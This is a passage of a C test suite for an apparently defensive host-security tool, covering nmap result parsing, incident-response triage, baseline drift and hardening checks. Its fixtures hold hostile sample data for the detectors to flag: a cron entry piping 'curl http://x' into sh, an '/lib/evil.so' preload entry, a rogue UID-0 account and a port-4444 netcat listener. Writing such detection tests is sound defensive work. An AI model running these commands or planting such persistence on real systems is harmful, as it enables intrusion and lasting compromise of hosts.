    if (r.nhosts == 1) {
        const NmHost *h = &r.hosts[0];
        CHECK(!strcmp(h->ipv4, "10.0.0.5") && !strcmp(h->ipv6, "fe80::1") &&
              !strcmp(h->mac, "00:11:22:33:44:55") && !strcmp(h->vendor, "Dell & Co"), "addresses");
        CHECK(h->names.len == 1 && !strcmp(h->name_types.items[0], "PTR"), "a name once (%zu)", h->names.len);
        CHECK(h->nports == 2 && !strcmp(h->ports[0].proto, "tcp") && h->ports[0].portid == 22 &&
              h->ports[0].ttl == 63 && h->ports[0].conf == 10 && h->ports[0].cpes.len == 1 &&
              !strcmp(h->ports[1].proto, "udp") && !strcmp(h->ports[1].state, "open|filtered"),
              "ports with protocols");
        CHECK(h->ports[0].scripts.len == 1 &&
              !strcmp(h->ports[0].scripts.items[0].output, "\n  256 aa (ECDSA)[0m\n<x>"),
              "script output decoded, the escape dropped (%s)",
              h->ports[0].scripts.len ? h->ports[0].scripts.items[0].output : "");
        CHECK(h->os.len == 1 && !strcmp(h->os.items[0], "Linux 5.X (96%)"), "OS guess");
        CHECK(h->uptime == 86400 && h->distance == 2 && h->hops.len == 1 &&
              !strcmp(h->hops.items[0], "1 10.0.0.1 0.50ms gw"), "uptime, distance, hop (%s)",
              h->hops.len ? h->hops.items[0] : "");
        CHECK(h->scripts.len == 1 && !strcmp(h->scripts.items[0].id, "smb-os-discovery"), "host script");
        CHECK(h->extraports.len == 1 && !strcmp(h->extraports.items[0], "997 closed tcp ports (reset)"),
              "extraports (%s)", h->extraports.len ? h->extraports.items[0] : "");
        char v[200];
        nm_version(&h->ports[0], v, sizeof v);
        CHECK(!strcmp(v, "OpenSSH 9.6 (protocol 2.0)"), "version (%s)", v);
    }
    CHECK(nm_scanned(&r, "tcp", 3389) && nm_scanned(&r, "tcp", 500) && !nm_scanned(&r, "tcp", 1001) &&
          nm_scanned(&r, "udp", 161) && !nm_scanned(&r, "udp", 22) && !nm_scanned(&r, "sctp", 1),
          "scanned lists");
    /* the view across runs */
    NmView view = {0};
    nm_view_apply(&view, &r, &r.hosts[0]);
    Buf open = {0}, spec = {0};
    nm_view_open(&view, &open);
    nm_view_open_spec(&view, &spec);
    CHECK(!strcmp(open.s, "22/tcp") && !strcmp(spec.s, "T:22"), "open (%s, %s)", open.s, spec.s);
    static const char x2[] =
        "<nmaprun args=\"nmap -p 22,80\" start=\"2000\"><scaninfo protocol=\"tcp\" services=\"22,80\"/>"
        "<host><status state=\"up\"/><address addr=\"10.0.0.5\" addrtype=\"ipv4\"/><ports>"
        "<port protocol=\"tcp\" portid=\"80\"><state state=\"open\" reason=\"syn-ack\"/>"
        "<service name=\"http\" product=\"nginx\" version=\"1.24\" method=\"probed\"/></port>"
        "</ports></host>";      /* cut short: no </nmaprun> */
    NmRun r2;
    CHECK(nm_parse(x2, sizeof x2 - 1, &r2, err, sizeof err) == 0 && !r2.complete && r2.nhosts == 1,
          "a run cut short reads as far as it goes");
    NmView before = {0};
    nm_view_apply(&before, &r, &r.hosts[0]);
    nm_view_apply(&view, &r2, &r2.hosts[0]);
    StrVec ch = {0}, op = {0};
    nm_view_diff(&before, &view, &ch, &op);
    CHECK(ch.len == 2 && !strcmp(ch.items[0], "gone 22/tcp ssh (closed)") &&
          !strcmp(ch.items[1], "new 80/tcp http nginx 1.24") && op.len == 1,
          "gone and new (%zu: %s / %s)", ch.len, ch.len ? ch.items[0] : "", ch.len > 1 ? ch.items[1] : "");
    CHECK(nm_view_get(&view, "udp", 53) != NULL, "a port the second run did not scan stays");
    sv_free(&ch);
    sv_free(&op);
    buf_free(&open);
    buf_free(&spec);
    nm_view_free(&view);
    nm_view_free(&before);
    nm_free(&r2);
    nm_free(&r);
    CHECK(nm_parse("<html/>", 7, &r, err, sizeof err) != 0 && strstr(err, "not nmap"), "not nmap's");
    CHECK(nm_in_list("1-3,7", 2) && nm_in_list("1-3,7", 7) && !nm_in_list("1-3,7", 5) &&
          !nm_in_list("x", 1) && !nm_in_list("", 1), "lists");
}

static IrPart *ir_make(IrParts *p, const char *name, const char *data)
{
    p->items = xrealloc(p->items, (p->len + 1) * sizeof *p->items);
    IrPart *x = &p->items[p->len++];
    p->cap = p->len;
    memset(x, 0, sizeof *x);
    snprintf(x->name, sizeof x->name, "%s", name);
    x->data = xstrdup(data);
    x->len = strlen(data);
    x->whole = 1;
    return x;
}

static int ir_says(const StrVec *v, const char *what)
{
    for (size_t i = 0; i < v->len; i++)
        if (strstr(v->items[i], what))
            return 1;
    return 0;
}

static void test_ir(void)
{
    /* the script: every piece but the histories, quoted for sh */
    StrVec only = {0};
    Buf s = {0};
    ir_script("tok", 7, &only, 0, &s);
    CHECK(strstr(s.s, "\npiece clock '") && strstr(s.s, "\npiece logs '"), "ir script: pieces");
    CHECK(!strstr(s.s, "piece shell-history"), "ir script: no history unless asked");
    CHECK(strstr(s.s, "\nD=7;") != NULL, "ir script: days");
    buf_free(&s);
    ir_script("tok", 7, &only, 1, &s);
    CHECK(strstr(s.s, "piece shell-history") != NULL, "ir script: --history");
    buf_free(&s);
    sv_push(&only, xstrdup("clock"));
    ir_script("tok", 7, &only, 0, &s);
    CHECK(strstr(s.s, "piece clock") && !strstr(s.s, "piece users-now"), "ir script: --only");
    buf_free(&s);
    sv_free(&only);
    CHECK(ir_piece_ok("auth") && !ir_piece_ok("nope"), "ir piece names");

    /* what came back: a banner, a forged marker, a NUL, one cut short */
    static const char got[] = "Welcome\n\nT0K begin clock\n12\nxx end clock\n\nT0K end clock\n"
                              "\nT0K begin preload\na\0b\nT0K end preload\n"
                              "\nT0K begin auth\nhalf";
    IrParts p = {0};
    ir_parse(got, sizeof got - 1, "T0K", &p);
    CHECK(p.len == 3, "ir parse: 3 pieces (%zu)", p.len);
    const IrPart *c = ir_part(&p, "clock");
    CHECK(c && c->whole && !strcmp(c->data, "12\nxx end clock\n"), "ir parse: forged marker kept");
    c = ir_part(&p, "preload");
    CHECK(c && c->len == 3 && !memcmp(c->data, "a\0b", 3), "ir parse: a NUL");
    c = ir_part(&p, "auth");
    CHECK(c && !c->whole && !strcmp(c->data, "half"), "ir parse: cut short");
    ir_parts_free(&p);

    /* worth a look */
    ir_make(&p, "clock", "1000100\n");
    ir_make(&p, "executables",
            "10\t0\t/usr/bin/bash\tbash \n11\t0\t/tmp/x`y\t./x \n12\t0\t/usr/bin/a (deleted)\ta\n"
            "13\t0\t/memfd:z (deleted)\tz\nbroken\n\t\t\n");
    ir_make(&p, "preload", "\n/lib/evil.so\n");
    ir_make(&p, "accounts", "root:x:0:0::/root:/bin/sh\nbob:x:1000:0::/:/bin/sh\ntoor:x:0:0::/:/bin/sh\n"
                            "-- groups\nwheel:x:0:\n");
    ir_make(&p, "scheduled", "-- /etc/cron.d/a\n# curl x\n* * * * * root curl http://x|sh\n"
                             "0 1 * * * root /usr/bin/true\n-- at\n/tmp/ \n");
    ir_make(&p, "ssh-keys", "recent\t2026-12-20 10:00\t/home/a/.ssh/authorized_keys\n");
    ir_make(&p, "setuid", "4755\troot:root\t2026-01-01\t/usr/bin/su\n4755\troot:root\t2026-12-01\t/tmp/s\n"
                          "4755\troot:root\t2026-12-01\t/tmp/s\n");
    Buf a = {0};
    for (int i = 0; i < 12; i++)
        buf_adds(&a, "2026-12-21T01:00:00+0000 h sshd-session[9]: Failed password for invalid user "
                     "x from 9.9.9.9 from 203.0.113.5 port 4 ssh2\n");
    buf_adds(&a, "2026-12-21T01:05:00+0000 h sshd[9]: Accepted password for bob from 203.0.113.5 port 5 "
                 "ssh2\n2026-12-21T01:06:00+0000 h sshd[9]: Accepted publickey for ann from 10.0.0.1 "
                 "port 5 ssh2\n2026-12-21T01:06:00+0000 h sshd[9]: Accepted for from \n");
    ir_make(&p, "auth", a.s);
    buf_free(&a);
    StrVec v = {0};
    ir_triage(&p, 1000000, &v);
    CHECK(ir_says(&v, "100 seconds ahead"), "ir: the clock");
    CHECK(ir_says(&v, "process 11 runs from a scratch folder: `/tmp/x?y`, as `./x`"), "ir: /tmp");
    CHECK(ir_says(&v, "process 12 runs a file since deleted"), "ir: deleted");
    CHECK(ir_says(&v, "process 13 runs from memory"), "ir: memfd");
    CHECK(!ir_says(&v, "process 10"), "ir: an ordinary process");
    CHECK(ir_says(&v, "`/lib/evil.so`"), "ir: ld.so.preload");
    CHECK(ir_says(&v, "account `toor`") && !ir_says(&v, "`bob` has") && !ir_says(&v, "wheel"),
          "ir: user ID 0");
    CHECK(ir_says(&v, "curl http://x|sh") && !ir_says(&v, "# curl"), "ir: cron");
    CHECK(ir_says(&v, "/home/a/.ssh/authorized_keys"), "ir: keys");
    int suids = 0;
    for (size_t i = 0; i < v.len; i++)
        suids += strstr(v.items[i], "setuid") != NULL;
    CHECK(suids == 1, "ir: setuid in /tmp, once (%d)", suids);
    CHECK(ir_says(&v, "accepted for `bob` from `203.0.113.5` after 12 failed"),
          "ir: a login after failures, a forged address not believed");
    CHECK(ir_says(&v, "12 failed ssh logins, from 1 address with 10 or more"), "ir: failures");
    CHECK(!ir_says(&v, "10.0.0.1"), "ir: an ordinary login");
    sv_free(&v);
    ir_parts_free(&p);
    ir_make(&p, "clock", "1000003\n");
    ir_triage(&p, 1000000, &v);
    CHECK(v.len == 0, "ir: nothing (%zu)", v.len);
    ir_parts_free(&p);

    /* many of a kind: the first ones and how many more */
    Buf many = {0};
    for (int i = 0; i < 30; i++)
        buf_adds(&many, "5\t0\t/tmp/a\ta\n");
    ir_make(&p, "executables", many.s);
    buf_free(&many);
    ir_triage(&p, 0, &v);
    CHECK(v.len == 9 && ir_says(&v, "22 more like that"), "ir: many (%zu)", v.len);
    sv_free(&v);
    ir_parts_free(&p);

    char st[24];
    CHECK(ir_stamp("2026-12-22 14:05", st, sizeof st) == 0 && !strcmp(st, "2026-12-22T14:05:00Z"),
          "ir stamp");
    CHECK(ir_stamp("2026-12-22T14:05:09Z", st, sizeof st) == 0 && !strcmp(st, "2026-12-22T14:05:09Z"),
          "ir stamp, whole");
    CHECK(ir_stamp("2026-02-30 14:05", st, sizeof st) && ir_stamp("2026-12-22", st, sizeof st) &&
          ir_stamp("2026-12-22 24:00", st, sizeof st) && ir_stamp("2026-12-22 14:05x", st, sizeof st) &&
          ir_stamp("2025-02-29 01:00", st, sizeof st), "ir stamp, bad ones");
    char *t = ir_timeline_add("# T\n\n- 2026-12-22T10:00:00Z a\n  more\n- 2026-12-22T12:00:00Z b\n\nend\n",
                              "2026-12-22T11:00:00Z", "mid\nx");
    CHECK(!strcmp(t, "# T\n\n- 2026-12-22T10:00:00Z a\n  more\n- 2026-12-22T11:00:00Z mid x\n"
                     "- 2026-12-22T12:00:00Z b\n\nend\n"), "timeline, between (%s)", t);
    free(t);
    t = ir_timeline_add("- 2026-12-22T10:00:00Z a\n\nend", "2026-12-22T11:00:00Z", "z");
    CHECK(!strcmp(t, "- 2026-12-22T10:00:00Z a\n- 2026-12-22T11:00:00Z z\n\nend"), "timeline, last (%s)", t);
    free(t);
    t = ir_timeline_add("# T", "2026-12-22T11:00:00Z", "z");
    CHECK(!strcmp(t, "# T\n- 2026-12-22T11:00:00Z z\n"), "timeline, first (%s)", t);
    free(t);
}

static int bl_says(const BlDrift *d, int task, const char *what)
{
    for (size_t i = 0; i < d->len; i++)
        if (d->items[i].task == task && strstr(d->items[i].text, what))
            return 1;
    return 0;
}

#define SHA_A "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"
#define SHA_B "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb"

static void test_baseline(void)
{
    /* the script: every piece, tools tested first, valid quoting */
    Buf s = {0};
    ir_script_of(BL_PIECES, "tok", IR_SETUP, "changes nothing there", BL_PIECE_MAX, 900, 1, &s);
    CHECK(strstr(s.s, "renice") && strstr(s.s, "t sha256sum") && strstr(s.s, "\npiece files '") &&
          strstr(s.s, "timeout 900"), "baseline script");
    CHECK(!strstr(s.s, ">&2"), "baseline script, quiet: nothing on stderr to mix in");
    buf_free(&s);
    CHECK(bl_kind_ok("listening", 9) && !bl_kind_ok("listen", 6) && !bl_kind_ok("id", 2), "kinds");

    /* facts from the pieces */
    IrParts p = {0};
    ir_make(&p, "users", "root\tuid 0, gid 0\nann\tuid 1000, gid 1000\n=ok\n");
    ir_make(&p, "sudo", "/etc/sudoers: root ALL=(ALL) ALL\n=ok\n");
    ir_make(&p, "packages", "kernel\t6.2\nkernel\t6.1\nbash\t5\n=ok\n");
    ir_make(&p, "listening", "tcp 0.0.0.0:22\tsshd\n");      /* no =ok: not known */
    ir_make(&p, "services", "=ok\n");                         /* known: none */
    ir_make(&p, "groups", "g\tgid 1\n=ok\n")->whole = 0;     /* cut short */
    ir_make(&p, "id", "0\n\n");
    Baseline a = {0};
    bl_from_parts(&p, &a);
    ir_parts_free(&p);
    CHECK(a.len == 5 && a.as_root && !a.broken[0], "facts (%zu)", a.len);
    Buf w = {0};
    bl_write(&a, &w);
    CHECK(strstr(w.s, "\npackages\tkernel\t6.1, 6.2\n") != NULL, "two of one key: together (%s)", w.s);
    CHECK(strstr(w.s, "# read: users sudo services packages\n") != NULL, "what was read (%s)", w.s);
    CHECK(!strstr(w.s, "tcp 0.0.0.0"), "a piece without =ok: none of it");
    Baseline b;
    CHECK(bl_read(w.s, &b) == 0 && bl_same(&a, &b) && b.as_root, "written and read back");
    buf_free(&w);
    bl_free(&a);
    bl_free(&b);
    CHECK(bl_read("nonsense", &b) == -1 && bl_read("# cnotes baseline 12\n", &b) == -1, "not a baseline");

    /* what changed */
    static const char head[] = "# cnotes baseline 1\n# host: h\n# taken: 2026-12-22T10:00:00Z\n"
                               "# as root: yes\n# read: users sudo listening files packages\n";
    static const char was[] =
        "users\troot\tuid 0, gid 0\nusers\tann\tuid 1000, gid 1\nusers\told\tuid 7, gid 7\n"
        "listening\ttcp 0.0.0.0:22\tsshd\n"
        "packages\tssl\t1\npackages\tbash\t5\npackages\tgone\t1\n"
        "files\t/usr/lib64/libssl.so\t" SHA_A " 755 root:root ok ssl\n"
        "files\t/usr/bin/ps\t" SHA_A " 755 root:root ok procps\n"
        "files\t/usr/bin/ssl\t" SHA_A " 755 root:root ok ssl\n"
        "files\t/usr/bin/su\t" SHA_A " 755 root:root ok bash\n"
        "files\t/usr/bin/gone\t" SHA_A " 755 root:root ok gone\n"
        "files\t/usr/bin/sh\tlink - - ok bash bash\n"
        "files\t/etc/passwd\t" SHA_A " 644 root:root differs setup\n"
        "files\t/etc/hosts\t" SHA_A " 644 root:root ok setup\n"
        "files\t/etc/resolv.conf\t" SHA_A " 644 root:root none -\n"
        "files\t/etc/ca\t" SHA_A " 644 root:root owned ssl\n"
        "files\t/etc/adjtime\t" SHA_A " 644 root:root none -\n";
    static const char is[] =
        "users\troot\tuid 0, gid 0\nusers\tann\tuid 1000, gid 2\nusers\ttoor\tuid 0, gid 0\n"
        "listening\ttcp 0.0.0.0:22\tsshd\nlistening\ttcp 0.0.0.0:4444\tn`c\n"
        "packages\tssl\t2\npackages\tbash\t5\npackages\tnmap\t7\n"
        "files\t/usr/lib64/libssl.so\t" SHA_B " 755 root:root ok ssl\n"
        "files\t/usr/bin/ps\t" SHA_B " 755 root:root differs procps\n"
        "files\t/usr/bin/ssl\t" SHA_B " 755 root:root differs ssl\n"
        "files\t/usr/bin/su\t" SHA_A " 4755 root:root ok bash\n"
        "files\t/usr/bin/sh\tlink - - differs bash dash\n"
        "files\t/usr/bin/x\t" SHA_B " 755 root:root none -\n"
        "files\t/etc/passwd\t" SHA_B " 644 root:root differs setup\n"
        "files\t/etc/hosts\t" SHA_B " 644 root:root differs setup\n"
        "files\t/etc/resolv.conf\t" SHA_B " 644 root:root none -\n"
        "files\t/etc/ca\t" SHA_B " 644 root:root owned ssl\n"
        "files\t/etc/adjtime\t" SHA_B " 644 root:root none -\n";
    Buf t1 = {0}, t2 = {0};
    buf_adds(&t1, head);
    buf_adds(&t1, was);
    buf_adds(&t2, head);
    buf_adds(&t2, is);
    BlDrift d = {0};
    CHECK(bl_read(t1.s, &a) == 0 && bl_read(t2.s, &b) == 0, "two baselines");
    bl_drift(&a, &a, "", &d);
    CHECK(d.len == 0 && !d.lost, "the same: nothing (%zu)", d.len);
    bl_drift_free(&d);
    bl_drift(&a, &b, "/etc/resolv.*", &d);
    CHECK(d.items[0].task && strstr(d.items[0].text, "does not match its package"), "tampered: first");
    CHECK(bl_says(&d, 1, "system file `/usr/bin/ps` changed, and does not match its package `procps`"),
          "a system file changed");
    CHECK(bl_says(&d, 1, "`/usr/bin/ssl` changed, and does not match its package `ssl`"),
          "tampered during its package's update");
    CHECK(!bl_says(&d, 1, "libssl") && bl_says(&d, 0, "2 files changed with those packages"),
          "an update's files: only counted");
    CHECK(bl_says(&d, 0, "1 package updated: `ssl`") && bl_says(&d, 1, "1 package installed: `nmap`") &&
          bl_says(&d, 1, "1 package removed: `gone`"), "packages");
    CHECK(bl_says(&d, 0, "`/etc/ca`") && !bl_says(&d, 1, "`/etc/ca`"), "owned, without a digest");
    CHECK(bl_says(&d, 1, "root by another name: new user `toor`"), "a second root");
    CHECK(bl_says(&d, 1, "user `ann` changed: `uid 1000, gid 2` (it was `uid 1000, gid 1`)"), "a user");
    CHECK(bl_says(&d, 1, "user `old` is gone"), "a user gone");
    CHECK(bl_says(&d, 1, "new listening port `tcp 0.0.0.0:4444`: `n?c`"), "a port, its words made safe");
    CHECK(!bl_says(&d, 1, "0.0.0.0:22"), "a port that stayed");
    CHECK(bl_says(&d, 1, "`/usr/bin/su` is now `4755 root:root` (it was `755 root:root`)"), "a mode");
    CHECK(bl_says(&d, 1, "system file `/usr/bin/sh` changed, and does not match its package"), "a link");
    CHECK(bl_says(&d, 1, "new file `/usr/bin/x`, from no package"), "a file from nowhere");
    CHECK(bl_says(&d, 1, "`/etc/hosts` changed") && !bl_says(&d, 1, "`/etc/hosts` changed, and"),
          "a config file: only that it changed");
    CHECK(!bl_says(&d, 1, "/etc/passwd") && bl_says(&d, 0, "as told above: `/etc/passwd`"),
          "what the users already said");
    CHECK(!bl_says(&d, 1, "resolv") && d.left_out == 1, "ignored (%d)", d.left_out);
    CHECK(!bl_says(&d, 1, "adjtime"), "a clock's file");
    int tasks = 0;
    for (size_t i = 0; i < d.len; i++) {
        tasks += d.items[i].task;
        CHECK(!strchr(d.items[i].text, '\n'), "one line");
    }
    CHECK(tasks == d.tasks, "tasks counted (%d, %d)", tasks, d.tasks);
    bl_drift_free(&d);
    bl_drift(&a, &b, "listening tcp *:4444\nusers *", &d);
    CHECK(!bl_says(&d, 1, "4444") && !bl_says(&d, 1, "toor") && d.left_out == 4, "ignored by kind (%d)",
          d.left_out);
    bl_drift_free(&d);

    /* what could be read then and not now: never "gone", and said */
    bl_free(&b);
    Buf t3 = {0};
    buf_adds(&t3, "# cnotes baseline 1\n# as root: yes\n# broken: awk\n# read: users groups\n"
                  "users\troot\tuid 0, gid 0\ngroups\tg\tgid 1\n");
    CHECK(bl_read(t3.s, &b) == 0 && !strcmp(b.broken, "awk"), "broken, kept");
    bl_drift(&a, &b, "", &d);
    CHECK(d.lost && bl_says(&d, 1, "its own `awk` does not work") && bl_says(&d, 1, "listening ports") &&
          !bl_says(&d, 1, "no longer listening"), "not read is not gone");
    CHECK(d.unread.s && !strcmp(d.unread.s, "groups"), "read now only (%s)", d.unread.s ? d.unread.s : "");
    bl_drift_free(&d);
    bl_fill(&b, &a);
    CHECK((b.read & a.read) == a.read, "filled from the old one");
    bl_drift(&a, &b, "", &d);
    CHECK(bl_says(&d, 1, "user `ann` is gone") && !bl_says(&d, 1, "listening"), "filled: only what was seen");
    bl_drift_free(&d);
    bl_free(&a);
    bl_free(&b);
    buf_free(&t1);
    buf_free(&t3);

    /* before trusting a first one */
    StrVec v = {0};
    bl_read(t2.s, &b);
    bl_doubts(&b, &v);
    CHECK(ir_says(&v, "account `toor` has user ID 0") &&
          ir_says(&v, "3 system files do not match their package: `/usr/bin/ps`, `/usr/bin/sh`") &&
          ir_says(&v, "1 file in the system folders is from no package: `/usr/bin/x`") &&
          !ir_says(&v, "/etc/"), "doubts");
    sv_free(&v);
    bl_free(&b);
    buf_free(&t2);
}

static int hd_state(const IrParts *p, const char *id, const char *found, const char *fixed)
{
    HdReport r;
    hd_judge(p, NULL, &r);
    int k = hd_check(id, strlen(id)), s = k < 0 ? -1 : r.r[k].state;
    if (k >= 0 && found && !(r.r[k].what.s && strstr(r.r[k].what.s, found)))
        s = -2;
    if (k >= 0 && fixed && !(r.r[k].fix.s && strstr(r.r[k].fix.s, fixed)))
        s = -3;
    hd_free(&r);
    return s;
}

#define HD(name, text) ir_make(&p, name, text "=ok\n")
#define RPM "id\tfedora\nlike\t\nsystemd\tyes\n"
#define DEB "id\tubuntu\nlike\tdebian\nsystemd\tyes\n"
#define SSHD "there\tyes\nrunning\tyes\nsettings\tread\nport\t22\n"

static void test_harden(void)
{
    Buf s = {0};
    ir_script_of(HD_PIECES, "tok", IR_SETUP, "changes nothing there", HD_PIECE_MAX, 900, 1, &s);
    CHECK(strstr(s.s, "\npiece sshd '") && strstr(s.s, "\npiece lynis '"), "harden script");
    buf_free(&s);
    int n = 0;
    for (; HD_CHECKS[n].id; n++)
        CHECK(hd_check(HD_CHECKS[n].id, strlen(HD_CHECKS[n].id)) == n && HD_CHECKS[n].todo, "a check's id");
    CHECK(n > 20 && n <= HD_MAX && hd_check("nope", 4) == -1, "the checks (%d)", n);

    IrParts p = {0};
    /* nothing read: nothing known, never passed */
    ir_make(&p, "id", "0\n\n");
    HdReport r;
    hd_judge(&p, NULL, &r);
    CHECK(r.pass == 0 && r.fail == 0 && r.unknown == n, "nothing read (%d %d %d)", r.pass, r.fail, r.unknown);
    hd_free(&r);
    ir_make(&p, "sshd", SSHD "permitrootlogin\tyes\npasswordauthentication\tyes\n");   /* no =ok */
    CHECK(hd_state(&p, "ssh-root-login", NULL, NULL) == HD_UNKNOWN, "a piece without =ok");
    ir_parts_free(&p);

    /* ssh */
    ir_make(&p, "id", "0\n\n");
    HD("system", RPM);
    HD("sshd", SSHD "dropin\tyes\npermitrootlogin\tyes\npasswordauthentication\tyes\n"
               "kbdinteractiveauthentication\tno\nusepam\tyes\npermitemptypasswords\tno\nx11forwarding\tyes\n"
               "ciphers\taes256-ctr,aes128-cbc\nmacs\thmac-sha1,hmac-sha2-256\n"
               "kexalgorithms\tcurve25519-sha256,diffie-hellman-group14-sha1\n"
               "pubkeyacceptedalgorithms\trsa-sha2-256,ssh-rsa,ssh-rsa-cert-v01@openssh.com\n"
               "authenticationmethods\tany\n");
    CHECK(hd_state(&p, "ssh-root-login", "PermitRootLogin yes", "sshd_config.d/00-hardening.conf") == HD_FAIL,
          "root by password");
    CHECK(hd_state(&p, "ssh-passwords", "`PasswordAuthentication yes`", "reload sshd") == HD_FAIL, "passwords");
    CHECK(hd_state(&p, "ssh-empty-password", NULL, NULL) == HD_PASS, "no empty passwords");
    CHECK(hd_state(&p, "ssh-weak-crypto", "`aes128-cbc`, `diffie-hellman-group14-sha1`, `ssh-rsa`",
                   "update-crypto-policies") == HD_FAIL, "weak algorithms, and hmac-sha1 let be");
    CHECK(hd_state(&p, "ssh-x11", NULL, NULL) == HD_FAIL, "X11");
    ir_parts_free(&p);
    ir_make(&p, "id", "0\n\n");
    HD("system", DEB);
    HD("sshd", SSHD "permitrootlogin\tyes\npasswordauthentication\tno\nkbdinteractiveauthentication\tyes\n"
               "usepam\tno\nauthenticationmethods\tany\n");
    CHECK(hd_state(&p, "ssh-root-login", NULL, NULL) == HD_PASS && hd_state(&p, "ssh-passwords", NULL, NULL) == HD_PASS,
          "root by key only, no PAM");
    ir_parts_free(&p);
    ir_make(&p, "id", "0\n\n");
    HD("system", DEB);
    HD("sshd", SSHD "permitrootlogin\tno\npasswordauthentication\tno\nkbdinteractiveauthentication\tyes\n"
               "usepam\tyes\nauthenticationmethods\tany\n");
    CHECK(hd_state(&p, "ssh-passwords", "Kbd", "top of `/etc/ssh/sshd_config`") == HD_FAIL &&
          hd_state(&p, "ssh-passwords", NULL, "reload ssh`") == HD_FAIL, "passwords by PAM, no drop-ins, Debian");
    ir_parts_free(&p);
    ir_make(&p, "id", "0\n\n");
    HD("sshd", SSHD "permitrootlogin\tyes\npasswordauthentication\tyes\n"
               "authenticationmethods\tpublickey,password publickey,keyboard-interactive\n");
    CHECK(hd_state(&p, "ssh-passwords", NULL, NULL) == HD_PASS, "a key as well as a password");
    ir_parts_free(&p);
    ir_make(&p, "id", "0\n\n");
    HD("sshd", SSHD "permitrootlogin\tyes\npasswordauthentication\tyes\n"
               "authenticationmethods\tpublickey password\n");
    CHECK(hd_state(&p, "ssh-passwords", NULL, NULL) == HD_FAIL, "a key or a password");
    ir_parts_free(&p);
    ir_make(&p, "id", "0\n\n");
    HD("sshd", "there\tyes\n");
    CHECK(hd_state(&p, "ssh-passwords", "not running", NULL) == HD_NA, "sshd not running");
    ir_parts_free(&p);
    ir_make(&p, "id", "1000\n\n");
    HD("sshd", "there\tyes\nrunning\tyes\n");
    CHECK(hd_state(&p, "ssh-passwords", NULL, NULL) == HD_UNKNOWN, "sshd -T without root");
    ir_parts_free(&p);

    /* the firewall: ssh's own port is let in first */
    ir_make(&p, "id", "0\n\n");
    HD("system", RPM);
    HD("sshd", "there\tyes\nrunning\tyes\nsettings\tread\nport\t2222\n");
    HD("firewall", "all\tread\n");
    CHECK(hd_state(&p, "firewall", NULL, "firewall-offline-cmd --add-port=2222/tcp") == HD_FAIL, "no firewall");
    ir_parts_free(&p);
    ir_make(&p, "id", "1000\n\n");
    HD("system", DEB);
    HD("firewall", "");
    CHECK(hd_state(&p, "firewall", NULL, NULL) == HD_UNKNOWN, "a firewall that needs root to see");
    ir_parts_free(&p);
    ir_make(&p, "id", "0\n\n");
    HD("system", RPM);
    HD("firewall", "firewalld\trunning\nzone public\tdefault\nzone trusted\tACCEPT\nall\tread\n"
                   "wide public\t1025-65535/tcp\nwide public\t1025-65535/tcp\n");
    CHECK(hd_state(&p, "firewall", "`trusted`", "set-default-zone=public") == HD_FAIL, "a zone that lets all in");
    CHECK(hd_state(&p, "firewall-range", "`1025-65535/tcp in zone public`", NULL) == HD_FAIL, "a wide range");
    ir_parts_free(&p);
    ir_make(&p, "id", "0\n\n");
    HD("system", "id\trhel\nlike\tfedora\nguest\twsl\n");
    HD("firewall", "all\tread\n");
    HD("access", "selinux\tDisabled\ncrypto\tLEGACY\n");
    CHECK(hd_state(&p, "firewall", NULL, NULL) == HD_NA && hd_state(&p, "mandatory-access", NULL, NULL) == HD_NA,
          "WSL: the host's");
    CHECK(hd_state(&p, "crypto-policy", "LEGACY", "--set DEFAULT") == HD_FAIL, "LEGACY");
    ir_parts_free(&p);

    /* SELinux: each way it can be wrong has its own way back */
    static const struct { const char *facts; int want; const char *how; } se[] = {
        { "selinux\tEnforcing\nselinux-config\tenforcing\n=ok\n", HD_PASS, NULL },
        { "selinux\tEnforcing\nselinux-config\tdisabled\n=ok\n", HD_FAIL, "put `SELINUX=enforcing`" },
        { "selinux\tPermissive\nselinux-config\tpermissive\n=ok\n", HD_FAIL, "setenforce 1" },
        { "selinux\tDisabled\nselinux-config\tdisabled\n=ok\n", HD_FAIL, "fixfiles -F onboot" },
        { "selinux\tDisabled\nselinux-boot\toff\n=ok\n", HD_FAIL, "remove-args selinux" },
        { "=ok\n", HD_UNKNOWN, NULL },
    };
    for (size_t i = 0; i < sizeof se / sizeof se[0]; i++) {
        ir_make(&p, "id", "0\n\n");
        HD("system", RPM);
        ir_make(&p, "access", se[i].facts);
        CHECK(hd_state(&p, "mandatory-access", NULL, se[i].how) == se[i].want, "SELinux %zu", i);
        ir_parts_free(&p);
    }

    /* the rest */
    ir_make(&p, "id", "0\n\n");
    HD("system", RPM);
    HD("accounts", "twin toor\t\nshadow\tread\nempty guest\t\nold bob\tMD5\nendless ann\tnever\n");
    HD("sudo", "ann ALL=(ALL) NOPASSWD: ALL\t\n");
    HD("keys", "");
    HD("modes", "secret /etc/shadow\t644 root root\nsecret /etc/gshadow\t640 root shadow\n"
                "secret /etc/sudoers\t440 bob root\nopen /etc/passwd\t646 root root\nopen /var/log\t775 root syslog\n");
    HD("files", "w /etc/x`y\t\nw /b\t\ncount w\t2\nd /srv\t\ncount d\t1\n");
    HD("kernel", "kernel/randomize_va_space\t0\nfs/protected_symlinks\t1\nnet/ipv4/tcp_syncookies\t2\n"
                 "net/ipv4/conf/all/accept_source_route\t0\nredirects net/ipv4/conf/eth0/accept_redirects\ton\n");
    HD("upkeep", "synced\tno\n");
    HD("ports", "tcp 22\t0.0.0.0 sshd\ntcp 6379\t0.0.0.0 redis-server\ntcp 23\t[::] telnetd\n"
                "tcp 514\t0.0.0.0 rsyslogd\n");
    HD("lynis", "there\tyes\nreport\tread\nreport_datetime_start\t2026-12-22 14:00:00\nhardening_index\t63\n"
                "warning[]\tAUTH-9308|No password `set`|-|-|\nsuggestion[]\tSSH-7408|Harden ssh|X11 (YES to NO)|-|\n"
                "warning[]\tnonsense\nwarning[]\t<b>|x|-|-|\n");
    CHECK(hd_state(&p, "root-twins", "toor", "vipw") == HD_FAIL && hd_state(&p, "no-password", "guest", NULL) == HD_FAIL &&
          hd_state(&p, "old-hashes", "bob", NULL) == HD_FAIL && hd_state(&p, "password-age", "ann", "chage") == HD_FAIL,
          "accounts");
    CHECK(hd_state(&p, "sudo-no-password", "NOPASSWD", NULL) == HD_FAIL &&
          hd_state(&p, "ssh-weak-keys", NULL, NULL) == HD_PASS, "sudo and keys");
